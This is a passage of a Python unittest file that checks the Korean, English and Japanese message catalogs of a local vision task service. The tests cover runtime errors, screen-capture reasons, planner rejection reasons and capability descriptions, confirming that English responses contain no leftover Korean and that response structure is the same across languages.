        """The text Korean users see must be identical, character for character, to the original text — a change to the Korean in the message file is caught here (if it was changed on purpose, update the fingerprint along with it).
        The text at the time the fingerprint was taken was compared with the sentences in the original code and confirmed identical."""
        import hashlib
        ko, en = (i18n.catalog(lg)["messages"] for lg in ("ko", "en"))
        ids = sorted(ko)
        self.assertEqual((len(ids), hashlib.sha256(json.dumps([[k, ko[k]] for k in ids], ensure_ascii=False).encode()).hexdigest()), PINNED_KO)
        self.assertEqual(ko["languages.note"], KO["PreparationScreen.test_korean_source_text_is_pinned.1"])   # only this sentence was changed on purpose (it adds facts about the areas with message ids)
        self.assertEqual([k for k, v in en.items() if HANGUL.search(v)], [])                 # no Korean is left in the English file
        self.assertEqual([k for k, v in en.items() if any(w in v.lower() for w in ("licence", "colour", "behaviour"))], [])   # spelling matches the response field names (license · color)
        self.assertEqual(i18n.Msg("session.not_found", KO["PreparationScreen.test_korean_source_text_is_pinned.2"], session_id="s").text("ko"), KO["PreparationScreen.test_korean_source_text_is_pinned.3"])   # when the id exists, the message file wins

    def test_runtime_manager_default_sentences_are_the_korean_source(self):
        """The local sLLM runtime manager's default sentences (ACTIONS) are the source text kept as Korean language data (tasks/lang/ko/sllm_runtime.json) — the Korean sllm.action.* in the language file is identical to them, character for character.
        Non-v1 responses (/api/sllm · preparation job records) keep the source text as now; only v1 responses (message · action in details) use the requested language."""
        import sllm_runtime as SL
        ko, en = (i18n.catalog(lg)["messages"] for lg in ("ko", "en"))
        self.assertEqual({k: ko.get(f"sllm.action.{k}") for k in SL.ACTIONS}, SL.ACTIONS)
        self.assertTrue(all(en.get(f"sllm.action.{k}") for k in SL.ACTIONS))
        for code in SL.ACTIONS:
            e = SL.SllmError(code)
            self.assertEqual(e.public(), {"code": code, "message": SL.ACTIONS[code], "action": SL.ACTIONS[code]})      # the default form is unchanged
            got = e.public(msgs=True)
            self.assertEqual(i18n.resolve(got), e.public())                                   # rendered in Korean, it equals the default form
            self.assertEqual(i18n.resolve(got, "en"), {"code": code, "message": en[f"sllm.action.{code}"], "action": en[f"sllm.action.{code}"]})
        e = SL.SllmError("start_failed", "RuntimeError: x", detail={"log_tail": "t"})       # text without an id (exception text) stays as is
        self.assertEqual(i18n.resolve(e.public(msgs=True), "en"), {"code": "start_failed", "message": "RuntimeError: x", "action": en["sllm.action.start_failed"], "detail": {"log_tail": "t"}})
        e = SL.SllmError("unavailable")                                                       # a code without a default sentence
        self.assertEqual((e.public(msgs=True), e.public()), ({"code": "unavailable", "message": "unavailable", "action": None},) * 2)
        mgr = SL.Manager(lambda *a: "", "o", sample=True)
        with self.assertRaises(SL.SllmError) as cm:                                           # text composed by the manager also keeps its source text · carries an id
            mgr.runtime_for("request_server")
        self.assertEqual((str(cm.exception), i18n.resolve(cm.exception.public(msgs=True)["message"], "en")),
                         (KO["PreparationScreen.test_runtime_manager_default_sentences_are_the_korean_source.1"], "The request_server runtime is not configured."))

    def test_english_request_gets_no_korean_and_no_raw_ids(self):
        from tasks import device, setup
        missing = {"runtime_dir": lambda: Path("/nonexistent/efantas-runtime"), "detector": lambda: None, "matcher": lambda: None, "verifier": lambda: {"cached": False, "card_id": "hf:x/y", "revision": None},
                   "open_detector": lambda: {"weights_cached": False, "card_id": "hf:x/y", "revision": None},
                   "plate_detector": lambda: {"weights_cached": False, "card_id": "hf:x/y", "revision": None}, "ocr_models": lambda: {"ready": False},
                   "reid_model": lambda: {"ready": False, "sha256_ok": False, "package": False, "card_id": "omz:x", "size_mb": 9.6}}
        keep = {k: getattr(device, k) for k in missing}
        try:                                                                                 # a PC with nothing prepared — everything comes out, including the guidance (how)
            for k, fn in missing.items():
                setattr(device, k, fn)
            en = self.status("en", interpretation={"available": {}})
            ko = self.status(interpretation={"available": {}})
        finally:
            for k, fn in keep.items():
                setattr(device, k, fn)
        self.assertEqual([p for p, s in _strings(en) if HANGUL.search(s)], [])
        self.assertEqual([s for _p, s in _strings(en) if s.startswith(("setup.", "session.", "languages."))], [])
        self.assertEqual([s for _p, s in _strings(en) if "{" in s and "command" not in s and "/api/" not in s], [])     # no unfilled placeholders (the {id} in a URL is a value)
        by = {i["id"]: i for i in en["items"]}
        self.assertTrue(all(i.get("how") for i in en["items"]))
        self.assertIn("GET /api/device/command/{command_id}", by["detector"]["how"]["note"])
        self.assertIn("GET /api/v1/commands/{id}", by["open_detector"]["how"]["note"])
        self.assertEqual(by["ocr"]["how"]["command"], "bash deploy/pc_tools/install_ocr.sh --python <server python>")
        self.assertIn("onnxruntime", by["person_reid"]["note"])
        kb = {i["id"]: i for i in ko["items"]}                                               # the Korean is the original sentence as is
        self.assertEqual(kb["detector"]["how"]["note"], KO["PreparationScreen.test_english_request_gets_no_korean_and_no_raw_ids.1"])
        self.assertEqual(kb["open_detector"]["how"]["note"], KO["PreparationScreen.test_english_request_gets_no_korean_and_no_raw_ids.2"])
        self.assertEqual(kb["ocr"]["how"]["command"], KO["PreparationScreen.test_english_request_gets_no_korean_and_no_raw_ids.3"])
        self.assertTrue(kb["person_reid"]["note"].endswith(KO["PreparationScreen.test_english_request_gets_no_korean_and_no_raw_ids.4"]))
        self.assertEqual({k: (v["state"], v["required"]) for k, v in by.items()}, {k: (v["state"], v["required"]) for k, v in kb.items()})   # the facts do not depend on the language
        for lang, items in (("ko", kb), ("en", by)):                                         # each item's guidance is the message of its own id
            c = i18n.catalog(lang)["messages"]
            for iid in ("runtime", "attribute_matcher", "ocr", "llm"):
                self.assertEqual(items[iid]["how"]["note"], c[f"setup.item.{iid}.how_note"], (lang, iid))
            for iid in ("attribute_verifier", "open_detector", "plate_detector", "person_reid"):
                self.assertEqual(items[iid]["how"]["note"], c["setup.download.note"].replace("{status_path}", "GET /api/v1/commands/{id}"), (lang, iid))
            self.assertEqual(items["person_reid"]["note"], c["setup.item.person_reid.note_unusable"], lang)
        self.assertFalse(HANGUL.search(self.status("en", interpretation={"available": {"local": True}})["items"][-1]["note"]))


class CaptureReasons(unittest.TestCase):
    def test_why_the_screen_cannot_be_captured_comes_in_the_request_language(self):
        from tasks import sessions
        from tasks.service import ServiceError
        keep = sessions.display_env
        sessions.display_env = lambda: {"XDG_SESSION_TYPE": "wayland", "WAYLAND_DISPLAY": "wayland-0"}
        try:
            b = sessions.backend()
            self.assertEqual((b["available"], b["type"], b["reason"], b["reason_code"]),
                             (False, "wayland", KO["CaptureReasons.test_why_the_screen_cannot_be_captured_comes_in_the_request_language.1"], "wayland"))
            tok = i18n.use("en")
            try:
                self.assertFalse(HANGUL.search(sessions.backend()["reason"]))
                self.assertEqual(sessions.backend()["reason_code"], "wayland")                  # the reason name does not depend on the language (the app binds consent to it)
            finally:
                i18n.reset(tok)
            with self.assertRaises(sessions.SessionError) as cm:
                sessions.normalize("screen", {"mode": "full"})
            e = cm.exception
            self.assertEqual((e.code, e.message), ("capture_backend_not_supported", KO["CaptureReasons.test_why_the_screen_cannot_be_captured_comes_in_the_request_language.2"] + b["reason"]))
            en = ServiceError(e.code, e.msg or e.message, e.status).text("en")
            self.assertFalse(HANGUL.search(en), en)                                          # before, a Korean reason was appended to the end of the English sentence
        finally:
            sessions.display_env = keep

    def test_each_reason_has_its_own_sentence_in_both_languages(self):
        from PIL import features
        from tasks import sessions
        ko, en = (i18n.catalog(lg)["messages"] for lg in ("ko", "en"))
        keep = (sessions.display_env, sessions.display_name, features.check_feature)

        def boom(_name):
            raise RuntimeError("x")
        cases = [("no_display", {"XDG_SESSION_TYPE": "x11"}, None, keep[2], {}), ("no_xcb", {"DISPLAY": ":9"}, ":9", lambda _n: False, {}),
                 ("pillow_unusable", {"DISPLAY": ":9"}, ":9", boom, {"error": "RuntimeError"})]
        try:
            for name, env, disp, check, params in cases:
                sessions.display_env, sessions.display_name, features.check_feature = (lambda env=env: env), (lambda disp=disp: disp), check
                want = ko[f"session.capture.{name}"]
                for k, v in params.items():
                    want = want.replace("{" + k + "}", v)
                self.assertEqual((sessions.backend()["available"], sessions.backend()["reason"], sessions.backend()["reason_code"]), (False, want, name), name)
                tok = i18n.use("en")
                try:
                    got, code = sessions.backend()["reason"], sessions.backend()["reason_code"]
                finally:
                    i18n.reset(tok)
                self.assertEqual(code, name)
                self.assertFalse(HANGUL.search(got), name)
                self.assertTrue(got.startswith(en[f"session.capture.{name}"].split("{")[0]), name)
        finally:
            sessions.display_env, sessions.display_name, features.check_feature = keep

    def test_no_monitor_at_all_does_not_show_a_raw_placeholder(self):
        from tasks import sessions
        keep = (sessions._backend, sessions.monitors)
        sessions._backend, sessions.monitors = (lambda: ({"available": True, "type": "x11", "display": ":9"}, None)), (lambda _d: [])
        try:
            with self.assertRaises(sessions.SessionError) as cm:
                sessions.normalize("screen", {"mode": "full"})
            self.assertEqual((cm.exception.code, cm.exception.message), ("source_not_found", KO["CaptureReasons.test_no_monitor_at_all_does_not_show_a_raw_placeholder.1"]))
        finally:
            sessions._backend, sessions.monitors = keep

    def test_the_language_note_is_translated_too(self):
        from tasks.service import TaskService
        self.assertIn("migrated", TaskService.languages()["note"])
        tok = i18n.use("en")
        try:
            note = TaskService.languages()["note"]
        finally:
            i18n.reset(tok)
        self.assertFalse(HANGUL.search(note), note)



class PlanReasonsFollowTheRequestLanguage(unittest.TestCase):
    """Reasons a plan cannot be made, and the alternatives, are not stored but answered directly to that request — they go out in the requested language. The Korean is the same as in the original code."""

    @classmethod
    def setUpClass(cls):
        import cv2
        import numpy as np
        from tasks.service import TaskService
        cls.root = Path(tempfile.mkdtemp(prefix="i18n_plan_"))
        cls.svc = TaskService(root=cls.root, server_instance_id="srv_i18n_plan")
        p = cls.root / "gray.png"
        cv2.imwrite(str(p), np.full((48, 64, 3), 127, np.uint8))
        cls.inp = cls.svc.register_path(str(p))

    @classmethod
    def tearDownClass(cls):
        import shutil
        shutil.rmtree(cls.root, ignore_errors=True)

    def readiness(self, lang, concept="person", conditions=(), constraints=None, overrides=None, **resolvers):
        from tasks import planner
        conds = [dict(c) for c in conditions]
        ids = [{"op": "condition", "condition_id": c["condition_id"]} for c in conds]
        task = {"spec_version": "efantas.task/v0", "task_id": "t", "request": "r", "action": "find", "inputs": [{"input_id": self.inp["input_id"], "kind": "image"}],
                "roles": [{"role_id": "o", "concept": concept}], "conditions": conds, "output": {"kind": "answer", "evidence": ["boxes"], "role_id": "o"},
                "constraints": constraints or {}, **({"match": {"semantics": "strict", "expr": ids[0] if len(ids) == 1 else {"op": "all", "args": ids}}} if ids else {})}
        rs = {"resolve_example": lambda v: self.svc._resolve_example(self.inp, v), "resolve_identity": self.svc._resolve_identity,
              "resolve_person_phrase": self.svc._resolve_person_phrase, **resolvers}
        tok = i18n.use(lang)
        try:
            plan, rd = planner.build(task, "0" * 64, self.inp, "plan_x", 1, overrides=overrides, **rs)
        finally:
            i18n.reset(tok)
        self.assertIsNone(plan)
        self.assertEqual(rd["state"], "unsupported")
        return rd

    @staticmethod
    def attr(cid, name, value):
        return {"condition_id": cid, "role_id": "o", "kind": "attribute", "attribute": name, "operator": "equals", "value": value}

    def test_a_policy_reason_inside_a_plan_reason_is_one_language(self):
        ko = self.readiness("ko", conditions=[self.attr("i1", "identity", "person_x")])
        self.assertEqual([(r["code"], r["message"]) for r in ko["reasons"]],
                         [("policy_identity_disabled", KO["PlanReasonsFollowTheRequestLanguage.test_a_policy_reason_inside_a_plan_reason_is_one_language.1"])])
        self.assertEqual(ko["alternatives"], [KO["PlanReasonsFollowTheRequestLanguage.test_a_policy_reason_inside_a_plan_reason_is_one_language.2"]])
        en = self.readiness("en", conditions=[self.attr("i1", "identity", "person_x")])
        self.assertEqual(en["reasons"][0]["code"], "policy_identity_disabled")
        self.assertTrue(en["reasons"][0]["message"].startswith("Condition 'i1': Not allowed (policy). Identification of real people is turned off."), en["reasons"][0]["message"])
        self.assertEqual([x for x in [en["reasons"][0]["message"], *en["alternatives"]] if HANGUL.search(x)], [])
        ja = self.readiness("ja", conditions=[self.attr("i1", "identity", "person_x")])
        self.assertEqual(ja, en)                                                             # a sentence missing in that language comes in English

    def test_a_reason_given_as_plain_text_keeps_the_korean_frame(self):
        """A reason without an id (plain text) is not put into the English template — rather than mixing two languages in one sentence, the original sentence is given as is."""
        plain = {"resolve_identity": lambda v, live=False: {"error": ("identity_reference_not_found", KO["PlanReasonsFollowTheRequestLanguage.test_a_reason_given_as_plain_text_keeps_the_korean_frame.1"])}}
        en = self.readiness("en", conditions=[self.attr("i1", "identity", "p")], **plain)
        self.assertEqual(en["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_a_reason_given_as_plain_text_keeps_the_korean_frame.2"])
        phrase = {"resolve_person_phrase": lambda: {"error": ("policy_person_phrase_disabled", KO["PlanReasonsFollowTheRequestLanguage.test_a_reason_given_as_plain_text_keeps_the_korean_frame.3"])}}
        en = self.readiness("en", conditions=[self.attr("a1", "description", "wearing a red scarf")], **phrase)
        self.assertEqual(en["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_a_reason_given_as_plain_text_keeps_the_korean_frame.4"])
        self.assertEqual([a for a in en["alternatives"] if HANGUL.search(a)], [])            # alternatives have their own messages, so they are in English

    def test_attribute_problems_keep_the_korean_text_and_carry_the_id(self):
        from tasks import attributes
        _, why = attributes.free_phrase(False, "car", KO["PlanReasonsFollowTheRequestLanguage.test_attribute_problems_keep_the_korean_text_and_carry_the_id.1"], "red")
        self.assertEqual((why["code"], why["msg"].id), ("value_not_supported", "attribute.free_phrase_needs_english"))
        self.assertEqual(why["message"], why["msg"].text("ko"))
        self.assertIn(KO["PlanReasonsFollowTheRequestLanguage.test_attribute_problems_keep_the_korean_text_and_carry_the_id.2"], why["message"])
        ko = self.readiness("ko", conditions=[self.attr("a1", "top.color", "plaid-ish!")])
        self.assertEqual(ko["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_attribute_problems_keep_the_korean_text_and_carry_the_id.3"])
        en = self.readiness("en", conditions=[self.attr("a1", "top.color", "plaid-ish!")])
        self.assertTrue(en["reasons"][0]["message"].startswith("Condition 'a1' (domain urban_street.person): 'top.color=plaid-ish!' is not in the vocabulary"), en["reasons"][0]["message"])
        self.assertEqual([x for x in [en["reasons"][0]["message"], *en["alternatives"]] if HANGUL.search(x)], [])
        self.assertTrue(any(a.startswith(KO["PlanReasonsFollowTheRequestLanguage.test_attribute_problems_keep_the_korean_text_and_carry_the_id.4"]) for a in ko["alternatives"]), ko["alternatives"])
        self.assertTrue(any(a.startswith("Domains examined: urban_street.person (conditions that do not resolve: top.color)") for a in en["alternatives"]), en["alternatives"])
        # where a fragment is rendered to text and put into another sentence, both are rendered in a language that has both messages — even if a translation file has only the outer message, two languages do not mix
        pair = ("plan.alt.domains_tried", "plan.alt.domain_failed_conditions")
        self.assertEqual([i18n.language_with(*pair, lang=lg) for lg in ("ko", "en", "ja")], ["ko", "en", "en"])
        self.assertEqual(i18n.language_with("session.not_found", "x.not_in_any_catalog", lang="en"), None)
        self.assertEqual(i18n.language_with("session.not_found", "plan.alt.domains_tried", lang="ja"), "en")   # if only one is in that language, the next language that has both

    def test_a_fragment_put_into_another_sentence_comes_in_the_same_language(self):
        """The 'domains looked at' alternative renders each domain's fragment to text and puts it into the outer sentence — even if a translation file has only one of the two, two languages do not mix in one sentence
        (checks that this spot in the planner renders both messages in the same language: the shipped files would not show the difference, so a temporary message folder is used)."""
        import shutil
        conds = [self.attr("a1", "top.color", "plaid-ish!")]
        want = next(a for a in self.readiness("en", conditions=conds)["alternatives"] if a.startswith("Domains examined: "))
        keep = i18n.CATALOG_DIR
        for only, text in (("plan.alt.domains_tried", "日本語の枠 {domains}"), ("plan.alt.domain_failed_conditions", "{domain}（日本語 {attributes}）")):
            tmp = Path(tempfile.mkdtemp(prefix="i18n_partial_"))
            try:
                for f in keep.glob("*.json"):
                    shutil.copy(f, tmp / f.name)
                ja = json.loads((tmp / "ja.json").read_text(encoding="utf-8"))
                ja["messages"][only] = text
                (tmp / "ja.json").write_text(json.dumps(ja, ensure_ascii=False), encoding="utf-8")
                i18n.CATALOG_DIR = tmp
                i18n.catalog.cache_clear()
                got = self.readiness("ja", conditions=conds)["alternatives"]
                self.assertIn(want, got, only)                                               # all of it in the first language that has both (English)
                self.assertEqual([a for a in got if "日本語" in a], [], only)
            finally:
                i18n.CATALOG_DIR = keep
                i18n.catalog.cache_clear()
                shutil.rmtree(tmp, ignore_errors=True)

    def test_pieces_put_into_a_sentence_follow_its_language(self):
        ko = self.readiness("ko", constraints={"max_memory_mb": 1, "max_latency_ms": 2})
        self.assertEqual([r["message"] for r in ko["reasons"]],
                         [KO["PlanReasonsFollowTheRequestLanguage.test_pieces_put_into_a_sentence_follow_its_language.1"],
                          KO["PlanReasonsFollowTheRequestLanguage.test_pieces_put_into_a_sentence_follow_its_language.2"]])
        en = self.readiness("en", constraints={"max_memory_mb": 1, "max_latency_ms": 2})
        self.assertEqual([r["message"][:44] for r in en["reasons"]], ["The memory limit (constraints.max_memory_mb)", "The latency limit (constraints.max_latency_m"])
        many = [self.attr(f"a{i}", "top.color", "red") for i in range(17)]
        self.assertEqual(self.readiness("ko", conditions=many)["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_pieces_put_into_a_sentence_follow_its_language.3"])
        self.assertEqual(self.readiness("en", conditions=many)["reasons"][0]["message"], "A request can have up to 16 attribute conditions (now 17).")

    def test_a_sentence_about_what_the_user_typed_keeps_the_typed_word(self):
        from tasks import device
        if device.detector() is None:                                                        # without a detector, the answer is 'setup needed', not 'not found' (fresh install)
            self.skipTest("no detector is prepared on this PC")
        ko = self.readiness("ko", concept=KO["PlanReasonsFollowTheRequestLanguage.test_a_sentence_about_what_the_user_typed_keeps_the_typed_word.2"])
        self.assertEqual(ko["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_a_sentence_about_what_the_user_typed_keeps_the_typed_word.3"])
        self.assertTrue(ko["alternatives"][0].startswith(KO["PlanReasonsFollowTheRequestLanguage.test_a_sentence_about_what_the_user_typed_keeps_the_typed_word.4"]))
        en = self.readiness("en", concept=KO["PlanReasonsFollowTheRequestLanguage.test_a_sentence_about_what_the_user_typed_keeps_the_typed_word.5"])
        self.assertEqual(en["reasons"][0]["message"], KO["PlanReasonsFollowTheRequestLanguage.test_a_sentence_about_what_the_user_typed_keeps_the_typed_word.6"])
        self.assertTrue(en["alternatives"][0].startswith("Targets that can be found: "))
        self.assertEqual([a for a in en["alternatives"][1:] if HANGUL.search(a)], [])


CAPS_DATA = (r"^\.models\[\d+\]\.concepts\[\d+\]$", r"^\.attributes\.other_domains\.[a-z_]+\.aliases\.[a-z_]+\[\d+\]$", r"^\.languages\.languages\[\d+\]\.name$")   # fields of the capability list where Korean may remain (data): Korean aliases of concepts · domain aliases · each language's own name


CAPS_PATHS = {   # capability list field → message id. This table catches an id swapped with another field's — update it when adding or moving a field
    ".actions.count.video": "capability.actions.count.video",
    ".actions.find.video": "capability.actions.find.video",
    ".actions.track.note": "capability.actions.track.note",
    ".not_expressible.rule": "capability.not_expressible.rule",
    ".special_conditions.selected.value": "capability.special.selected.value",
    ".special_conditions.selected.note": "capability.special.selected.note",
    ".special_conditions.example.value": "capability.special.example.value",
    ".special_conditions.example.note": "capability.special.example.note",
    ".commands.what": "capability.commands.what",
    ".commands.server_check": "capability.commands.server_check",
    ".commands.async.how": "capability.commands.async.how",
    ".commands.async.cancel_how": "capability.commands.async.cancel_how",
    ".commands.async.note": "capability.commands.async.note",
    ".identity.what": "capability.identity.what",
    ".identity.collected_realtime": "capability.identity.collected_realtime",
    ".identity.collect.what": "capability.identity.collect.what",
    ".identity.collect.how": "capability.identity.collect.how",
    ".identity.collect.not_enabled": "capability.identity.collect.not_enabled",
    ".identity.condition.role": "capability.identity.condition.role",
    ".identity.how": "capability.identity.how",
    ".identity.person_phrases.what": "capability.identity.person_phrases.what",
    ".identity.person_phrases.how": "capability.identity.person_phrases.how",
    ".identity.person_phrases.not_enabled": "capability.identity.person_phrases.not_enabled",
    ".identity.face_blur.what": "capability.face_blur.what",
    ".identity.not_enabled": "capability.identity.not_enabled",
    ".setup.what": "capability.setup.what",
    ".setup.prepare": "capability.setup.prepare",
    ".setup.deploy": "capability.setup.deploy",
    ".model_library.what": "capability.model_library.what",
    ".model_library.how": "capability.model_library.how",
    ".model_library.formats[0].what": "capability.model_library.format.safetensors",
    ".model_library.formats[1].what": "capability.model_library.format.onnx",
    ".model_library.formats[1].errors[0]": "capability.model_library.error.consent_required",
    ".model_library.formats[1].errors[1]": "capability.model_library.error.file_required",
    ".model_library.formats[0].errors[3]": "capability.model_library.error.format_changed",
    ".model_library.formats[1].errors[11]": "capability.model_library.error.format_changed",
    ".model_library.license_notice.when": "capability.model_library.license_notice.when",
    ".model_library.policy": "capability.model_library.policy",
    ".quick_answer.what": "capability.quick_answer.what",
    ".quick_answer.how": "capability.quick_answer.how",
    ".quick_answer.sends.image": "capability.quick_answer.sends.image",
    ".quick_answer.sends.video": "capability.quick_answer.sends.video",
    ".quick_answer.sends.session": "capability.quick_answer.sends.session",
    ".quick_answer.consent": "capability.quick_answer.consent",
    ".sessions.app_capture.source.label": "capability.sessions.app_capture.label",
    ".sessions.app_capture.source.mode": "capability.sessions.app_capture.mode",
    ".sessions.app_capture.how": "capability.sessions.app_capture.how",
    ".sessions.camera_streams.how": "capability.sessions.camera_streams.how",
    ".sessions.app_capture.ingest": "capability.sessions.app_capture.ingest",
    ".sessions.how": "capability.sessions.how",
    ".sessions.use[0]": "capability.sessions.use.photo",
    ".sessions.use[1]": "capability.sessions.use.clip",
    ".sessions.use[2]": "capability.sessions.use.watch",
    ".sessions.use[3]": "capability.sessions.use.now",
    ".sessions.consent": "capability.sessions.consent",
    ".sessions.preview": "capability.sessions.preview",
    ".sessions.storage": "capability.sessions.storage",
    ".capture.how": "capability.capture.how",
    ".capture.then": "capability.capture.then",
    ".attributes.roles": "capability.attributes.roles",
    ".attributes.note": "capability.attributes.note",
    ".attributes.free_phrases.what": "capability.attributes.free_phrases.what",
    ".attributes.free_phrases.condition.attribute": "capability.attributes.free_phrases.attribute",
    ".attributes.free_phrases.rules[0]": "capability.attributes.free_phrases.rule.english",
    ".attributes.free_phrases.rules[1]": "capability.attributes.free_phrases.rule.self_only",
    ".attributes.free_phrases.rules[2]": "capability.attributes.free_phrases.rule.kind_as_concept",
    ".attributes.free_phrases.rules[3]": "capability.attributes.free_phrases.rule.person_concept",
    ".attributes.free_phrases.rules[4]": "capability.attributes.free_phrases.rule.not_live_or_reading_parent",
    ".attributes.free_phrases.rules[5]": "capability.attributes.free_phrases.rule.claim",
    ".attributes.free_phrases.rules[6]": "capability.attributes.free_phrases.rule.person_stop",
    ".attributes.free_phrases.person.what": "capability.attributes.free_phrases.person.what",
    ".attributes.free_phrases.person.how": "capability.attributes.free_phrases.person.how",
    ".attributes.free_phrases.confirmation.user": "capability.attributes.free_phrases.confirmation.user",
    ".attributes.free_phrases.confirmation.local_vlm": "capability.attributes.free_phrases.confirmation.local_vlm",
    ".attributes.free_phrases.confirmation.external_vlm": "capability.attributes.free_phrases.confirmation.external_vlm",
    ".attributes.free_phrases.confirmation.record": "capability.attributes.free_phrases.confirmation.record",
    ".plan_edits.how": "capability.plan_edits.how",
    ".plan_edits.forbidden[0]": "capability.plan_edits.forbidden.intent",
    ".plan_edits.forbidden[1]": "capability.plan_edits.forbidden.blocks",
    ".plan_edits.forbidden[2]": "capability.plan_edits.forbidden.paths",
    ".plan_edits.on_unsupported": "capability.plan_edits.on_unsupported",
    ".conditions.text.roles": "capability.conditions.text.roles",
    ".reading.what": "capability.reading.what",
    ".reading.shapes[0]": "capability.reading.shape.all",
    ".reading.shapes[1]": "capability.reading.shape.on_object",
    ".reading.shapes[2]": "capability.reading.shape.plate",
    ".reading.shapes[3]": "capability.reading.shape.condition",
    ".reading.result": "capability.reading.result",
    ".reading.not_yet[0]": "capability.reading.not_yet.video",
    ".reading.not_yet[1]": "capability.reading.not_yet.two_levels",
    ".reading.not_yet[2]": "capability.reading.not_yet.or_parent",
    ".reading.not_yet[3]": "capability.reading.not_yet.meaning",
    ".request_checks.dropped_modifiers.what": "capability.request_checks.dropped.what",
    ".request_checks.dropped_modifiers.not_checked": "capability.request_checks.dropped.not_checked",
    ".request_checks.dropped_modifiers.limits[0]": "capability.request_checks.dropped.limit.named",
    ".request_checks.dropped_modifiers.limits[1]": "capability.request_checks.dropped.limit.predicate",
    ".request_checks.dropped_modifiers.limits[2]": "capability.request_checks.dropped.limit.has_condition",
    ".request_checks.dropped_modifiers.limits[3]": "capability.request_checks.dropped.limit.parsing",
    ".request_checks.capture_context.what": "capability.request_checks.capture_context.what",
    ".request_checks.capture_context.anchor": "capability.request_checks.capture_context.anchor",
    ".request_checks.capture_context.not_checked": "capability.request_checks.capture_context.not_checked",
    ".request_checks.scene_narrowing.what": "capability.request_checks.scene_narrowing.what",
}


def _shape(o):
    """Keys · types · list lengths — the shape a language must not change"""
    if isinstance(o, dict):
        return {k: _shape(v) for k, v in o.items()}
    if isinstance(o, list):
        return [_shape(v) for v in o]
    return type(o).__name__


class WhatTheAppShowsFromCapabilities(unittest.TestCase):
    """Guidance in the capabilities document that the app shows as is goes out in the requested language. The prompt given to the interpreter LLM is the same whatever the request language."""

    @classmethod
    def setUpClass(cls):
        from tasks.service import TaskService
        cls.svc = TaskService(root=Path(tempfile.mkdtemp(prefix="i18n_caps_")), server_instance_id="srv_i18n_caps")

    def caps(self, lang):
        tok = i18n.use(lang)
        try:
            return self.svc.capabilities()
        finally:
            i18n.reset(tok)

    def test_plan_edit_meanings_are_added_when_the_contract_is_sent(self):
        from tasks import planner
        from tasks.service import ServiceError
        ko_cat = i18n.catalog("ko")["messages"]
        self.assertEqual([k for k, v in planner.PLAN_EDITS.items() if "meaning" in v], [])  # the value-check table has no text (kept in one place only)
        ko, en = self.caps("ko")["plan_edits"]["allowed"], self.caps("en")["plan_edits"]["allowed"]
        self.assertEqual(list(ko), ["detector", "score_min", "verifier", "duration_s"])
        self.assertEqual(list(ko["score_min"]), ["min", "max", "defaults", "meaning"])
        for k in ko:
            self.assertEqual(ko[k]["meaning"], ko_cat[f"plan.edit.{k}"])
            self.assertFalse(HANGUL.search(en[k]["meaning"]), k)
            self.assertEqual({a: b for a, b in en[k].items() if a != "meaning"}, planner.PLAN_EDITS[k])
        with self.assertRaises(ServiceError) as cm:
            self.svc.make_plan("t", "p", overrides={"score_min": 5})
        self.assertEqual(list(cm.exception.details["allowed"]), ["score_min"])
        self.assertEqual(cm.exception.details["allowed"]["score_min"]["meaning"], ko_cat["plan.edit.score_min"])

    def test_notes_shown_in_the_app_come_in_the_request_language(self):
        ko, en = self.caps("ko"), self.caps("en")
        ko_cat = i18n.catalog("ko")["messages"]
        self.assertEqual(len(ko["not_expressible"]["kinds"]), 10)
        self.assertEqual(ko["not_expressible"]["kinds"][0], KO["WhatTheAppShowsFromCapabilities.test_notes_shown_in_the_app_come_in_the_request_language.1"])
        self.assertEqual(ko["not_expressible"]["kinds"][-2:], [KO["WhatTheAppShowsFromCapabilities.test_notes_shown_in_the_app_come_in_the_request_language.2"], KO["WhatTheAppShowsFromCapabilities.test_notes_shown_in_the_app_come_in_the_request_language.3"]])
        self.assertTrue(ko["inputs"]["video"]["note"].endswith(KO["WhatTheAppShowsFromCapabilities.test_notes_shown_in_the_app_come_in_the_request_language.4"]))
        self.assertIn("(GET /api/v1/runs/{run_id}/timeline)", en["inputs"]["video"]["note"])   # paths are not translated — braces stay as well
        self.assertEqual((ko["reading"]["scripts"], ko["reading"]["quality"]), (ko_cat["capability.reading.scripts"], ko_cat["capability.reading.quality"]))
        shown = [*en["not_expressible"]["kinds"], en["inputs"]["video"]["note"], en["reading"]["scripts"], en["reading"]["quality"],
                 *[m["open_vocabulary"]["note"] for m in en["models"] if m.get("open_vocabulary")]]
        self.assertEqual(len(shown), 14)
        self.assertEqual([x for x in shown if HANGUL.search(x)], [])

    def test_the_whole_document_comes_in_the_request_language(self):
        """All description text in the capability list (block specs · licenses · actions · sessions · model library · attribute vocabulary guidance · identity bundle …) goes out in the request language.
        Only data fields may keep Korean (CAPS_DATA). The shape (keys · types · list lengths) is the same whatever the language, and a Korean request gets the original text as is."""
        import re
        ko, en, ja = self.caps("ko"), self.caps("en"), self.caps("ja")
        data = [re.compile(x) for x in CAPS_DATA]
        for lang, caps in (("en", en), ("ja", ja)):
            left = [(path, v) for path, v in _strings(caps) if HANGUL.search(v) and not any(r.search(path) for r in data)]
            self.assertEqual(left, [], lang)
            self.assertEqual(_shape(caps), _shape(ko), lang)
            json.dumps(caps)
        self.assertTrue([v for path, v in _strings(en) if any(r.search(path) for r in data) and HANGUL.search(v)])   # data fields are not translated (the aliases are still there)
        old = {("quick_answer", "consent"): KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.1"],     # text from the original code (Korean unchanged)
               ("sessions", "consent"): KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.2"],
               ("not_expressible", "rule"): KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.3"]}
        for (a, b), text in old.items():
            self.assertEqual(ko[a][b], text)
        self.assertEqual(en["quick_answer"]["consent"], "Runs only with consent to external sending and the id of the quote the user saw. It is never called automatically.")
        self.assertEqual(ko["identity"]["not_enabled"], KO["WhatTheAppShowsFromCapabilities.test_the_whole_document_comes_in_the_request_language.4"])
        self.assertTrue(en["identity"]["not_enabled"].startswith("Not allowed (policy)."))
        # API paths that look like placeholders stay verbatim in every language
        self.assertTrue(en["commands"]["async"]["cancel_how"].startswith("POST /api/v1/commands/{command_id}/cancel "))
